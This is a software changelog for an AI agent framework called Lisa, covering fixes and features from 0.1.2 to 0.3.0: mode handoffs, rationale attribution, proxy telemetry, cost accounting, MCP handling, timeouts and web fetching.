  `routing_targets` check alone covers the self case. Approval resumption never
  needed the exemption — it re-enters the mode that owns the pending approval
  directly and does not traverse this function.

- **The handoff success message attributes its rationale to the model.** A
  successful mode handoff returns kernel-authored prose plus the model's own
  `rationale`, which was echoed unmarked as `Rationale: <text>`. The transcript
  then could not distinguish a sentence the model wrote from kernel evidence —
  the same confabulation surface that makes a model-authored claim look
  authoritative to anything reading the history later, including the model on a
  subsequent turn. The echo is now `Rationale (model-supplied): <text>`.

- **Handoff rationale attribution names the real author.** `39bc8703` labelled
  the echoed `transition_stage` rationale "model-supplied" unconditionally. The
  kernel writes rationales too — the forced-action enforcer and the plan-driven
  handoff both synthesize a call, and the dispatcher reads `rationale` back out
  of `tool_arguments` exactly as it does for a model call — so the kernel's own
  sentence ("Kernel-forced transition handoff: 2 non-compliant dispatch(es)
  reached the cap …") was echoed as the model's. That is the same
  misattribution the label exists to prevent, and worse than the unmarked form
  because it asserts a wrong author rather than none. The label now follows the
  call id: kernel-synthesized calls are minted with a kernel prefix
  (`forced_*`, `planned_handoff_*`), so `_rationale_label` is the single
  authority for who composed the text. Covered by a helper-level test and an
  end-to-end forced-handoff test; both verified to fail against the
  unconditional label.
- **A stall yield now shows the operator how to escape it.** A recovery stall
  blocks the turn and yields; only a slash command clears it. Those commands
  were built and placed in `data["remediation"]` but never in
  `response_text`, so a text-only transport showed "A previous step stalled
  and needs your input to continue" with no way to act. A plain-sentence reply
  cannot clear a stall — the affirmative-resume path fires only when an
  approval is pending. The recorded session shows the cost: turns 486-488
  yielded the same stall three times while the operator answered "approved",
  "proceed", and "let's pick up where we left off"; every reply was correct and
  none could escape. The commands are now appended to the text as a footnote,
  following the completion-block convention (never replaces surfaced content,
  idempotent so a thread entry replayed through the digest does not double it).
- **Multi-step plans produced mid-turn now reach the operator.** Two code paths
  stage a rendered plan for the response, and only one was wired: turn start set
  `state.plan_prefix`, which `_append_post_turn_content` prepends, while the
  mid-turn handoff path (`_record_turn_plan_position`) set only
  `state.turn_plan_position`. Every planner escalation happens mid-turn, so
  plans were produced and discarded — 56 produced across the recorded session
  and 2 visible, measured by the kernel's own "Kernel-driven handoff from the
  plan result" signal rather than by response text (which cannot show a
  mid-turn plan at all). `_record_turn_plan_position` now also stages the
  prefix. Single-step plans are deliberately not prefixed: a one-line chain
  describes the handoff the model is already making, so rendering it adds
  ceremony without information. The plan still lands on `turn_plan_position`
  and still drives the handoff for that case.
- **The `task_goal: diagnostic` marker now matches its documentation.** The
  guide promised "case-insensitive, tolerates interior whitespace and a missing
  space after the colon", but detection compared against the literal
  `"[task_goal: diagnostic]"` while *stripping* used a whitespace-tolerant
  regex. A variant was therefore removed from the message — looking accepted —
  while the turn still resolved `implementation` and blocked, then told the
  operator to declare a diagnostic they had just declared. Detection and
  stripping now share one pattern, so a declaration cannot be removed without
  being read; a regression test asserts that invariant directly rather than
  enumerating spellings. An unrecognized value (`[task_goal: investigation]`)
  fails closed to `implementation` with a log line instead of silently
  accepting a declaration it does not understand. The block message now names
  the syntax to type rather than mentioning an operator override that has no
  CLI flag behind it.
- **A rejected mode handoff no longer reports success.** `_intercept_mode_handoff`
  emitted `tool_dispatch_complete` unconditionally after calling
  `_execute_mid_turn_handoff`, which signals a rejected handoff (target outside
  the mode's routing targets, or an unknown target mode) only by returning
  `handoff_to=None`. A refused handoff therefore recorded as
  `ok: True` / `transition: "handoff"` with the refused target under
  `handoff_to`, while the sibling unknown-target branch correctly recorded
  `ok: False` / `transition: "unknown"`. Two rejections, opposite telemetry: a
  reader of the stage stream could not tell a refused handoff from an applied
  one. The already-computed `handoff_to is not None` is now the discriminator;
  a rejection reports `ok: False` with `transition: "rejected"`, leaves
  `handoff_to` null, and names the target in `rejected_target`, so no consumer
  mistakes a refused target for an achieved handoff. Dispatch behavior is
  unchanged.
- **Effect receipts record the mode that dispatched them.** A turn can span
  several modes — it enters in one, hands off mid-turn, and may hand off
  again — but the thread entry records only the *entry* mode. Completion was
  therefore scoped by the entry mode, so work done by a later mode in the same
  turn did not count. In the operator's history 184 of 203 handoff-bearing
  turns carried receipts and 115 of those carried write receipts; all were
  attributed to the entry mode regardless of which mode actually ran them.
  `EffectReceipt` now carries `mode_id`, stamped from
  `state.active_mode_id` at dispatch, and completion matches per receipt
  rather than per entry. Receipts persisted before the field existed fall back
  to the entry mode, so existing threads keep deriving as they did.
- **Workflow step completion no longer miscounts or hides finished work.** Two
  defects in `derive_workflow_view`'s matching, both from giving every step its
  own forward search window:
  - One receipt could complete several steps that shared a `mode_id`. Two
    `coding` steps with one `coding_commit` ticked both boxes, and a 3-step plan
    collapsed to "complete" after a single write. Each thread entry now
    completes at most one step.
  - A step's evidence was invisible if it landed before an earlier step
    finished, because that step's window started at `plan_entry_index + idx`.
    A step whose commit had already landed stayed marked open indefinitely. Each
    step now scans from the plan onward; the per-mode check still prevents a
    step from claiming another mode's work.
- **A `## Plan` block must open the response to count as a workflow.** The
  parser searched anywhere in the text, so a document containing a plan
  example — including a fenced one — became a live workflow that steered
  routing. `_render_plan_markdown` prepends the block, so the header is now
  anchored at the start of the response.
- **The executor now receives the plan on the turn that created it.** The
  handoff context read the plan only from `hooks.workflow.workflow_position()`.
  On the creating turn the plan is staged on `state.turn_plan_position` and
  nothing is persisted yet, so the plan shown to the user was withheld from the
  mode asked to execute it (the 2026-08-09 plan-amnesia incident). The turn-local
  plan is now preferred, with the view as fallback.
- **`discussion_briefing` pre-turn timeout raised 15s → 45s.** The 15s
  budget expired twice on 2026-10-26, and `thinker` treats a pre-turn
  failure as a skip — so the turn silently ran without the briefing it was
  configured to receive. 45s comfortably covers a provider round trip plus
  one synthesis call.

### Documentation

- **`docs/CODING_WORKFLOW.md` now documents the checked-commit `task_goal`
  contract.** The gate's own block message told operators to "declare
  `task_goal: diagnostic` on the task, or pass the operator diagnostic
  override at task creation" — and no documentation named the actual
  surface, which is the inline `[task_goal: diagnostic]` message marker
  (`runtime/src/runtime/handle_message.py`). Adds the fail-closed default,
  the marker syntax, the `delegate` operation's per-child parameter, and
  the write-receipt mutation guard that keeps a declaration from laundering
  a mutating task.

## [0.3.0] - 2026-10-26


### Added

- **Provider-proxy telemetry and routing.** Packs can declare a `status:`
  block on a proxy entry (`url_path`, dotted `fields`); `/proxy` reports
  per-proxy readiness, protocol, served providers, startup error, and the
  declared live counters, plus the provider→proxy routing map. Every
  `model_call` stage carries `proxy_route` (`via: proxy|direct`), and
  `IntrospectSnapshot.proxy_pool_health` / `LisaSelfModelArtifact` carry the
  same view into the self-model. A stats fetch failure is reported separately
  from process health — missing telemetry is not a zero-savings measurement.
- **`providers: [all]` wildcard.** A pack can declare that its proxy serves
  every provider the session can call; the runtime expands the sentinel
  against the session model manifest into one sibling process per provider
  (`<proxy_id>.<provider>`, sequential ports, one upstream each). Which
  providers a proxy can serve comes from the provider-gateway seam
  (`ProviderGatewayProvider.proxy_protocol_for`), so a third-party gateway
  pack declares its own answer instead of editing the host. Providers a proxy
  cannot serve (Google's native REST client, Bedrock's boto3 client, Azure's
  endpoint-bound client) are skipped and logged, as are providers speaking a
  different wire protocol, ports past the TCP range, and sibling ids declared
  explicitly.
- **Per-server `protocol_version:` pin** for `runtime_kind: http` servers that
  speak a modern stateless MCP version whose own handshake rejects it. The pin
  skips negotiation and adopts the declared version directly; the value is
  validated at parse time against the versions the installed client supports.
- **Pack-derived binary releases.** `binary_download.version` is now optional:
  a pack that omits it downloads the release tagged `v<pack version>`, so the
  tag the pack was installed from is the single version selector.
- **MCP input-required pauses** surface through the tool seam. An
  `InputRequiredResult` keeps the server session connected, sets
  `input_required` / `input_request`, and renders a notice into `output_text`
  so the model sees that the tool paused rather than answered.
- **`task_goal` declaration for delegate children.** `DelegationSpec` and the
  core pack's `delegate` parameters accept `implementation` (default) or
  `diagnostic`, so a child declares its own intent instead of inheriting the
  parent's.
- Go Connector SDK server contract ([docs/GO_CONNECTOR_SDK.md](docs/GO_CONNECTOR_SDK.md))
  and mode taxonomy ([docs/MODE_TAXONOMY.md](docs/MODE_TAXONOMY.md)).

- **Canonical per-call cost and pack-declared proxy telemetry.**
  `estimate_call_cost_usd` is now the single pricing model: the prompt side
  splits three ways (uncached / cache-read / cache-write), because pricing a
  cache population at the ordinary prompt rate understates any turn that warms
  one, and an unpriced rate falls back to the prompt rate so an incomplete
  manifest never yields a free call. The turn runner computes it at all three
  call sites and ships it on `model_call_complete`, so transports stop
  re-deriving pricing from their own copy of the manifest. The provider's own
  reported charge (`CompletionUsage.provider_cost_usd`, OpenRouter
  `usage.cost`) is carried through unchanged and persisted as
  `TokenUsageEvent.provider_cost_usd` — authoritative where present, and a
  reconciliation signal rather than a replacement. The context *walk* was
  never the billable basis: on a cache-heavy turn it reads up to 30x what the
  provider bills, and pricing every prompt token at the uncached rate
  overstated OpenRouter turns by up to 1075%.
- **`ProxyTelemetrySpec` for proxy savings.** A pack declares, in its `status`
  block, which response headers carry which counters, the unit, and which
  counter is the turn's saving. A proxy that rewrites a request can only
  report what it saved on the response, and the harness must not hard-code any
  proxy's vocabulary, so the pack owns the field names. The gateway lifts the
  declared headers per call and the turn records them under
  `TokenUsageEvent.extra.proxy_telemetry`; extending the vocabulary is a
  manifest edit, not a code change. Counters the proxy did not send are
  omitted rather than written as zero, so "no saving on this call" stays
  distinguishable from "saved nothing", and a `savings_field` naming no
  declared header is rejected at load.
- **`context.workspace_root` in the session plan.** `ContextPlan` accepts a
  typed optional `workspace_root`, which `_StrictSessionModel` previously
  rejected outright (`extra="forbid"`). The compiler validates non-emptiness
  only; the host resolves the path, matching how `context.models.path` works.
- **Automated test selection for the commit gate.**
  `scripts/check_tests.py` runs the package tier from Git state instead of a
  declared path list. The changed set is the union of the working tree and the
  committed delta against a base, so work that was committed before the gate
  runs is still counted; a tree-only read could be narrowed to nothing by
  committing first and leaving a documentation-only edit behind. The base
  resolves to the most recent merge-base across `origin/main` and `main`, so a
  stale candidate cannot widen the delta to include other people's commits. An
  unresolvable base, an unowned path, a cross-cutting path, or a kernel change
  escalates to the full suite rather than guessing. `--base`, `--paths`,
  `--dry-run`, and `--cwd` override the defaults.
- **`ToolHooks.post_dispatch_result`.** An optional hook receiving a pack
  tool's id, arguments, rendered output, and an opaque per-turn/per-child
  token. The kernel stringifies the result first and passes the string in, so
  a host can decorate what the model sees without mutating a tool's own
  `output_text` (which slices parse as JSON). The hook runs on both the
  in-process and read-cache-hit paths, is advisory — a raising hook is logged
  and the undecorated output wins — and touches no kernel vocabulary beyond
  the call itself.

### Changed

- **Proxy failures degrade to the direct endpoint.** A proxy process that
  exits mid-session drops its route; the affected provider's cached client is
  invalidated and the next call re-resolves against the provider's direct
  endpoint. The turn boundary attempts one bounded restart, supervised by the
  same OTP-style budget as MCP warm servers (3 restarts / 60s, then
  permanently failed, single-flight). A dead proxy now costs the compression
  savings, never a hung model call.
- **`delegate` and `fork` operation timeouts raised** from 300s to 900s and
  120s to 600s respectively, so a child is not cancelled mid-flight before its
  own armed budget can force a graceful partial result.
- **A turn whose provider stream stalls now finalizes gracefully.** A
  `StreamIdleTimeout` previously escaped `run_turn`; the host rendered "Turn
  failed" and discarded the turn's receipts and thread entry. The loop now
  finalizes with the partial work preserved and an honest diagnostic naming
  the stall. Read-loop tracking counts any tool whose resolved effect is
  `read`, so pack read tools feed the nudge's repeat basis.
- **Checked-commit turns fail closed.** A turn that never invoked its worktree
  producer is accepted without a verified commit only when its task declares
  `task_goal: diagnostic` *and* made no writes; an undeclared task is an
  implementation task. The blocker names the declaration that would allow the
  soft-accept. An accepted diagnostic turn is stamped
  `completion_contract="diagnostic_soft_accept"` for audit. Operators declare
  intent with `[task_goal: diagnostic]` in the message, which is consumed and
  stripped before the request reaches the model or the thread.
- **MCP manifests are parsed once per startup** and threaded to both ambient
  tool-id resolution and server registration, instead of each layer re-reading
  every manifest. `${VAR}` expansion and child-environment compilation take an
  explicit environment mapping, replacing the process-global `os.environ`
  export window: the ambient environment is never mutated.
- **MCP binary handling is faster.** Configured downloads run concurrently,
  and a cached binary whose size and `mtime_ns` still match its sidecar is
  trusted without re-hashing.
- `docs/TESTING.md` documents test-selection tiers (unit / package / full)
  with a changed-file to testpaths table, so verification can select the
  affected package's suites — including both halves of a package's split
  test layout — and escalate to the full suite before push. Kernel tests
  share one `lisa-catalog` subprocess for the whole session, cutting the
  offline suite from ~3m11s to ~1m35s locally.
- **Provider endpoints are gateway knowledge, not a host table.** The host no
  longer tabulates each provider's API base URL. The
  `ProviderGatewayProvider` seam answers with `direct_base_url_for`, next to
  the existing `proxy_protocol_for`, so a third-party gateway pack declares
  where its provider lives without editing the host. The runtime keeps only
  the precedence — session manifest, then a typed `HostConfig` override, then
  the seam default. Overrides are one mapping (`LISA_PROVIDER_BASE_URLS`, or
  the legacy `LISA_OLLAMA_HOST` / `LISA_OPENAI_BASE_URL` /
  `LISA_OPENROUTER_BASE_URL` / `LISA_ANTHROPIC_BASE_URL`) captured once at
  config construction instead of deferred `getenv` calls inside client
  factories. `LISA_OPENAI_BASE_URL` is new: OpenAI previously had no
  override at all.

- **`applyTo` now filters instruction injection instead of labelling it.**
  Scoped instruction bodies no longer enter the system prompt on every turn.
  The system prompt keeps always-on files, instructions that declare no
  `applyTo`, and skill bodies; instructions that declare one are deferred and
  appended to the first in-process pack-tool result carrying a matching path,
  at most once per turn and per fork/delegate child. On this repository that
  moves 13 instruction files (19,188 bytes) out of the per-turn system prompt,
  leaving 1,165 bytes unconditional, and a turn that reads a `**/*.py` file
  receives only the four matching bodies.
- **Skill bodies load on demand instead of every turn.** The system prompt now
  carries a skill index — name, description, and the `SKILL.md` path — and the
  model reads a body when its task matches, matching Copilot's progressive
  loading. On a 30-skill corpus that is 18.7 KB of index instead of 224.8 KB of
  bodies (92% less). Loading is an ordinary source-scope file read of the named
  path, so no loader tool or pack change was needed. `disable-model-invocation:
  true` is now honored: the flag was parsed by the SDK and read nowhere, so a
  skill that opted out of model loading was injected anyway. Such a skill is
  now neither listed nor injected — Lisa has no skill-slash surface, so listing
  guidance the model may not load would be the worse outcome. `context: fork`
  remains parsed-but-unused; running a fork skill as a subturn is a separate
  change.
- **Copilot customization rendering and scoped matching moved to the SDK.** The
  block rendering, skill index, path normalization, and `applyTo` selection now
  live in `sdk/content/_copilot_rendering.py` rather than the host runtime.
  Customization content shaping is domain logic, and the SDK contract already
  owns customization parsing; keeping it in the runtime also made the helpers
  unreachable from the kernel test suite. `HostRuntime` keeps only what is
  genuinely host-scoped: workspace-root resolution, discovery, caching, and
  per-dispatch-token dedupe. No behavior change.

### Fixed

- Cold MCP servers are selected by their published tool prefix, not their
  server id. Once ambient ids became capability-prefixed
  (`storage.write_file`), matching on `lisa-storage.` matched nothing, so
  every mode silently lost all ambient MCP-native tools — including
  `write_file`, which made storage truthfully report itself read-only.
- Resuming a capped turn no longer re-pauses before any model call. The pause
  snapshot leaves the stuck-in-stage counter one below the cap;
  `resume_after_pause` now resets the stage counters alongside the granted
  iteration allowance, so the operator's reply reaches the model instead of
  yielding a second harness-authored exhaustion diagnostic on a turn that did
  no work (the 2026-10-25 turns 970/971 incident). A raw continuation restored
  without the resume path still re-pauses cleanly.
- A crashed proxy reports `failed`, not `skipped`, and a successful restart
  clears its resolved error, so `/proxy` and `operational_health` no longer
  hide an outage behind a stale readiness row.
- Operation module-path inference no longer depends on test-run collection
  order. The package-base walk in `sdk.content._catalog` anchored on a bare
  `find_spec` leaf-name hit; an unrelated same-named package elsewhere on
  `sys.path` hijacked the walk. It now anchors at the topmost importable level
  whose spec search locations actually cover the walked directory.
- An input-required MCP result is no longer treated as a transport failure.
  The call requested the pause the SDK would otherwise raise, and the
  previously disconnected server now stays connected.
- A model whose manifest declares an OpenAI-compatible `base_url` (xAI,
  vLLM, a self-hosted gateway) now reaches that endpoint on the *direct*
  client path too. The OpenAI client factory had hardwired the public
  constant, so manifest precedence was unreachable there even though the
  resolver returned the right answer: the proxy upstream and the direct call
  disagreed, and the direct call went to `api.openai.com`.
- Endpoint defaults can no longer drift between the resolver and the client
  factories. Two of the four defaults were re-typed as literals in the
  gateway module, so editing the "single source of truth" changed the proxy
  upstream but not the direct client.
- Effectful tool dispatch is withheld when the recovery record failed.
  `_begin_recovery_record` is best-effort, so a persistence error left
  `recovery_item_id` empty and the call dispatched anyway — effectful work
  could start with no durable record of it. A dispatch is now refused when a
  recovery service is configured, no work-item id came back, and the retry
  policy is not `safe`. The policy is resolved before `begin` is attempted, so
  it still describes the call's effect when `begin` fails; read-only (`safe`)
  calls still dispatch, since losing their record cannot leave an unrecorded
  mutation behind. The refusal returns a tool result naming the reason and the
  store, and the loop stays alive so the model can finalize rather than being
  mistaken for an empty completion.
- `turn.completed` is emitted after the thread entry is appended, and its
  payload carries `turn_index` and `task_id`. The event previously preceded
  the append and carried no locator, so a consumer could not tell whether the
  turn was durable and could not reach the entry that owns the effect-receipt
  ledger — while the payload docstring claimed the link existed.

### Documentation

- Documented three assurance and scope boundaries that the code already
  implements but the guides did not state. [Coding workflow](docs/CODING_WORKFLOW.md)
  now names an empty required-check set as an assurance limit — such a task may
  finish on a real changed commit and a clean worktree while certifying nothing
  about correctness — and says a caller needing checks must declare a non-empty
  set in policy. [Router design](docs/ROUTER_DESIGN.md) states that a fork or
  delegate child gets fresh model history because `prior_messages` is skipped,
  and that shared hooks and reassembled context make a child a fresh
  conversation rather than an isolation boundary. [Logging](docs/LOGGING.md)
  separates event-bus decision telemetry from OpenTelemetry tool/operation
  spans, and records that span emission is implemented while host export
  hierarchy remains unproven.
- Documented the automated test-selection gate in `docs/TESTING.md`, and
  recorded the release-relevant schema and semantics changes above in the
  upgrade notes.

### Upgrade notes

- **A model's manifest `base_url` now governs the direct client call as well
  as the proxy upstream.** Sessions that declared an OpenAI-compatible
  endpoint and silently reached `api.openai.com` directly will now call the
  declared host. Verify credentials there if the endpoint requires them.
- **Provider endpoints are configured through one mapping.**
  `HostConfig.provider_base_urls` (from `LISA_PROVIDER_BASE_URLS`, or the
  legacy per-provider variables) replaces reading endpoint variables inside
  the client factories. A host that set those variables after constructing
  `HostConfig` must now set them before, or pass the mapping explicitly.
  `LISA_OPENAI_BASE_URL` is newly honoured. Provider defaults are no longer
  importable host constants — read them from the gateway seam.
- **`MCPBinaryDownload` field order changed** to
  `(repository, binary_name, version=None)`, and `version` is now optional.
  Construct it with keywords; positional construction from an external pack
  raises. Pack manifests should omit `version` to follow their own release.
- **Checked-commit turns now block by default.** A checked-commit task that
  runs diagnostics instead of committing must declare `task_goal: diagnostic`
  (or `[task_goal: diagnostic]` in the operator message). Undeclared tasks
  are treated as implementation tasks and must verify a commit.
- **`delegate` and `fork` child timeouts are longer** (300→900s, 120→600s).
  A host that relied on the old ceilings to bound its own turn budget should
  re-check its per-turn wall budget.
- **Cost is now reported from the canonical model, not the context walk.**
  `model_call_complete` carries `cost_usd` computed by
  `estimate_call_cost_usd`, plus the cache sub-counters. A transport that
  priced turns itself from manifest rates should read the stamped figure
  instead; doing both double-counts cache-heavy turns. `provider_cost_usd` is
  present only when the provider reports it.
- **Scoped instructions are no longer in the system prompt.** Instruction
  files that declare `applyTo` are injected on the first matching pack-tool
  result instead, at most once per turn and per child. Prompt caches keyed on
  the system prefix will see a shorter prefix, and instructions for paths the
  turn never reads are never delivered. A turn that reads no matching path
  receives none of them.
- **Skill bodies load on demand.** The system prompt carries an index (name,
  description, `SKILL.md` path) instead of every body. A skill with
  `disable-model-invocation: true` is now neither listed nor injected.
- **`TurnHooks.post_dispatch_result` is new and optional.** A host that
  implements it receives a pack tool's id, arguments, rendered output, and an
  opaque per-turn/per-child token; a raising hook is logged and the
  undecorated output wins.
- **`turn.completed` now carries `turn_index` and `task_id`** and is emitted
  after the thread entry is appended. A consumer that treated its arrival as
  proof of nothing in particular can now rely on the entry being durable when
  the event is observed.
- Upgrade the framework distributions and bundled packs together to 0.3.0,
  then restart the host. Alternate memory providers must still declare the
  `memory` capability and its required tools in their MCP manifest.

## [0.2.0] - 2026-10-24

### Added

- Selectable MCP capability providers, including version-pinned binary servers
  with checksum-verified downloads and caching.
- Hosts can pass `surface_type` and `surface_id` through `build_runtime` and
  supply extra context item builders to `handle_message`. Pack-provided items
  take precedence when item IDs collide.
- End-to-end scenarios can declare surface identity and verify it through
  the harness.

### Fixed

- The stuck-in-stage guard counts only iterations in the current turn, not
  earlier conversation turns in the same workflow mode. New turns get a fresh
  stage budget; within-turn nudges and caps still apply.
- Git subdirectory pack installs use the pack key for package-name policy
  checks, including URLs with multiple fragment parameters.
- In-process memory server initialization uses the default backup retention
  when the shared argument namespace lacks `backup_keep`.

### Changed

- Catalog and authored-content adapters reuse long-lived stdio MCP sessions
  instead of starting a Python server for every call. Framework setup prewarms
  catalog and content concurrently; catalog invalidation also clears the
  persistent server cache. Sessions close at process exit and can be closed
  explicitly with `close_shared_sessions()`.
- A local startup profile measured catalog/content adapter time falling from
  approximately 24.8 seconds to 4.4 seconds. These are diagnostic observations,
  not an end-to-end latency guarantee; the model calls differed between runs.
- **Tracked follow-up:** same-configuration framework rebuilds can retain
  cached authored text after files change. The
  [prompt startup spec](docs/SPEC/PROMPT_STARTUP.md) prioritizes refresh and
  runtime-owned teardown before further in-process startup optimization.
- Memory provider bindings now live in pack MCP manifests instead of runtime
  aliases. Providers publish the stable `memory.add`, `memory.search`, and
  `memory.list` contract; additional memory tools are provider-dependent.

### Upgrade notes

- Upgrade the framework distributions and bundled packs together to 0.2.0,
  then restart the host. Hosts release separately; reinstalling an older
  framework version does not include the turn-budget fix.
- Alternate memory providers must declare the `memory` capability and its
  required tools in their MCP manifest. Select the active provider with
  `providers.capabilities.memory`; runtime-specific memory aliases are gone.
  See the [memory architecture](docs/MEMORY_ARCHITECTURE.md).
- New host context-builder and surface-identity parameters are optional.
  Existing callers can omit them.

## [0.1.2] — 2026-10-23

### Changed

#### A turn's wall budget now bounds its in-flight model call and finalization tail

- **What:** the turn loop bounds every in-iteration model completion by
  the turn budget's remaining wall time (`_bound_by_wall_deadline`).
  `budget_forces_final` was only consulted at iteration boundaries, so
  one in-flight model call could overrun the budget: the 2026-10-21 turn
  923 incident had a delegate child armed at 270s (its operation's 300s
  registry timeout minus the 30s grace) that was cancelled mid-flight by
  the registry's hard `asyncio.wait_for` — twice — while its last model
  call was still streaming (14s of completion left in flight). The child
  turn never reached its own graceful finalization.
- **Why:** boundary checks cannot see time pass inside an iteration, so
  the armed child deadline and the outer hard cancel raced, and the hard
  cancel won exactly when the child was doing its most valuable work.
- **What:** the finalization tail is bounded by the same remaining
  budget — the forced no-tools final completion, the terminal-stage
  summary completion, and the checked-commit verifier. A verifier skipped
  for a spent budget reports the work as unverified (evidence `None`)
  instead of failing the turn; the forced-final helpers keep their
  legacy unbounded behavior when the caller passes no budget.
- **What:** a wall-budget expiry that lands mid-call no longer raises out
  of the turn. The loop breaks to finalization (`wall_budget_expired` on
  the turn state, read in the `while` condition), receipts captured by
  earlier iterations flow to the parent, and the child-turn classifier
  names the resumable artifacts in the interrupted child's error
  message.
- **Tests:** `kernel/tests/test_wall_deadline_finalize.py` (the
  in-flight cancellation, the bounded finalization tail, the
  remaining-budget arithmetic including the no-anchor case, the
  interrupted-child resume hint, and the delegate child finalizing
  before its registry cancel).

#### Delegate/fork hard timeouts surface the child's completed work

- **What:** `DelegationResult` and `ForkChildResult` now carry the
  child's effect receipts, and the pack renderers list completed write
  artifacts (`capability_id` → `artifact_id`). An interrupted or
  force-yielded child's error message names the artifacts it already
  wrote ("It already completed writes on … — verify and resume those
  artifacts instead of re-creating them").
- **What:** when the `delegate` or `fork` operation itself hard-times
  out (the registry cancel, which discards the child's pending report
  but not its applied edits or created worktree), the model-facing tool
  error says so and directs the parent to check for completed work
  (`coding_list_worktrees` / `coding_status`) and resume it instead of
  re-delegating from scratch — the 2026-10-21 duplicate-work outcome.
- **Why:** the timeout hid two different facts behind one error: the
  child's report was lost, and its side effects were already real.
  Distinguishing them turns a duplicated redo into a resumable job.
- **Tests:** `kernel/tests/test_wall_deadline_finalize.py`, the
  delegate/fork pack suites.

#### Copilot prompts became agents, and the code review agent resolves its own scope

- **What:** the two prompt files under `.github/prompts/` are gone. GitHub
  Copilot deprecated prompt files, so a prompt is an agent with a different
  file extension. The `code-review.prompt.md` prompt is now folded into the
  [Code Reviewer agent](.github/agents/code-review.agent.md), and the
  `doc-drift.prompt.md` prompt is folded into the
  [documentation drift instruction](.github/instructions/doc-drift-audit.md).
- **What:** the Code Reviewer agent now resolves the changeset itself when
  the user does not name a range. It takes the range from the chat context
  if one was given, otherwise reviews the working tree, otherwise the most
  recent commit. Previously the agent refused to infer scope and the
  separate prompt did the resolving, so a user who asked the agent to
  "review my changes" got a question instead of a review.
- **Why:** the prompt existed only to bridge a gap the agent deliberately
  left open. With prompts deprecated, the gap had to close somewhere, and
  the user-facing outcome — ask for a review, get a review — is better
  served by one agent that resolves its own scope.
- **What:** the documentation drift audit stays an instruction, because it
  describes a way of working that applies whenever a doc or its code
  changes, not only when someone asks for an audit. The instruction now
  also carries the two things the prompt added: a findings table with
  file-and-line evidence, and the requirement to present findings before
  editing anything.

### Added

#### A documentation gate, and a CI matrix that skips documentation-only changes

- **What:** a new [Docs workflow](.github/workflows/docs.yml) runs
  `scripts/check_docs.py` on every push and pull request. The gate checks
  the maintained documentation corpus — the guides under `docs/`, the
  root-level policy files, and every package `README.md` or
  `AUTHORING.md` — for relative links that do not resolve, `#anchor`
  fragments that match no heading, code fences with no language or no
  closing fence, files that do not end with exactly one newline, trailing
  whitespace, and lists that start without a blank line. It is stdlib-only,
  so it needs no workspace install.
- **Why:** the full quality, test, and coverage matrix is the right gate
  for a code change and the wrong gate for a prose change. A guide edit
  was paying for a six-job, three-platform test run that could not observe
  anything about the edit, while the defects a prose change actually
  causes — a moved file behind a link, a renamed heading behind an anchor
  — went unchecked because no job looked at the documentation at all.
- **What:** the [CI workflow](.github/workflows/ci.yml) now skips its
  matrix when a push or pull request changes only documentation
  (`docs/**`, root-level `*.md`, and any `README.md` or `AUTHORING.md`).
  The documentation gate still runs, so a doc-only change is still
  checked.
- **Not affected:** Markdown that the runtime or the agent host loads is
  not documentation. Pack content (modes, operations, prompts, sessions),
  test fixtures, and the Copilot customization files under `.github/` all
  run the full matrix, because a change to any of them changes behavior
  rather than prose.
- **Release safety:** the release workflow calls both CI and the
  documentation gate, and a `workflow_call` trigger ignores path filters,
  so a tag build is validated regardless of which files the release
  commit touched.

### Fixed

#### A spent wall deadline no longer leaves an unawaited coroutine behind

- **What:** `_bound_by_wall_deadline` closes the awaitable it was
  handed before it raises `TimeoutError` for an already-spent wall
  budget. The caller has already constructed the coroutine, so
  dropping it untouched left it to the garbage collector, which
  reported it as never awaited.
- **Why:** the 2026-10-22 RuntimeWarning incident, distinct from the
  2026-10-21 delegate overrun above. The end-of-turn checked-commit
  verifier is the boundary most often already spent, so the warning
  fired there and named a coroutine that had never run:
  `RuntimeWarning: coroutine '_resolve_checked_commit_evidence' was
  never awaited`. The verifier was skipped by design for a spent
  budget (its evidence is reported as unverified, not as a failure);
  the warning only added noise to an honest outcome.
- **Not changed:** a spent deadline still raises `TimeoutError`, and
  the skipped coroutine body still never runs. The close disposes of
  the coroutine the caller already built; it does not start it.
- **Tests:** `kernel/tests/test_wall_deadline_finalize.py`
  (`test_spent_wall_deadline_closes_unawaited_coroutine`,
  `test_spent_wall_deadline_collects_without_never_awaited_warning`).

#### `fetch_page` reaches bot-defended sites, and no longer serves stale content as a fresh success

- **What:** the SDK fetch primitive now sends the navigation headers a
  browser sends on a top-level document request (`Sec-Fetch-Dest`,
  `Sec-Fetch-Mode`, `Sec-Fetch-Site`, `Upgrade-Insecure-Requests`)
  alongside its User-Agent. A 2026-10-20 benchmark over 17 research
  targets (medium, theatlantic, HN, Wikipedia, arxiv, StackOverflow,
  Substack, Reuters, BBC, GitHub, HuggingFace, Anthropic, TechCrunch)
  measured **76% HTTP-200 success before and 88% after**; the live
  end-to-end rate through `fetch_page` is 88% (15/17). The two
  remaining refusals (StackOverflow 403, Reuters 401) are bot
  protections that no header set defeats.
- **Why:** `fetch_page` sent a bare `User-Agent: lisa_framework` and
  nothing else, which bot defenses read as a scripted client. The
  ablation matters: the User-Agent *string* was never the deciding
  factor — an honest `LisaHarness/0.1.1 (+…)` UA, a bare bot token, and
  a full Chrome impersonation all measured the same 88% once the
  navigation headers were present, and 71–76% without them. Lisa
  therefore identifies itself plainly rather than spoofing a browser,
  and the win comes from the headers that describe a real navigation.
- **What:** an HTTP error status is no longer masked by the stale-cache
  fallback. `raise_for_status()` raises `HTTPStatusError`, which is an
  `httpx.HTTPError`, so a 403 was caught by the *network error* handler
  and answered with 24-hour-old content reported as `status 200`. Only
  genuine transport errors (connection refused, timeout) fall back to
  the stale cache now; a refused fetch raises `FetchStatusError`
  carrying the status code, and `fetch_page` reports it plainly so the
  model tries a different source instead of synthesizing from stale
  text.
- **What:** the fetch primitive keeps a cookie jar across fetches, so a
  site that gates content behind a `Set-Cookie` challenge can be
  fetched at all. Each fetch previously built a fresh
  `httpx.AsyncClient`, so a cookie was never carried forward: a
  challenge could never be completed. Cookies set on a redirect hop are
  kept too (`client.cookies`, not `response.cookies`, which holds only
  the final response's).
- **What:** `FetchPolicy` gained `extra_headers`,
  `browser_navigation_headers`, and `persist_cookies` so a host
  fetching an API rather than a page can opt out of the navigation
  headers or supply its own.
- **Tests:** `sdk/tests/test_fetcher.py` (navigation headers and the
  opt-out, the redirect-hop guard in both directions, the cookie jar and
  its opt-out, and the status-honest error path alongside the retained
  transport-error stale fallback), `sdk/packs/core/tests/test_fetch_page_tool.py`
  (the status error surfaced to the model).

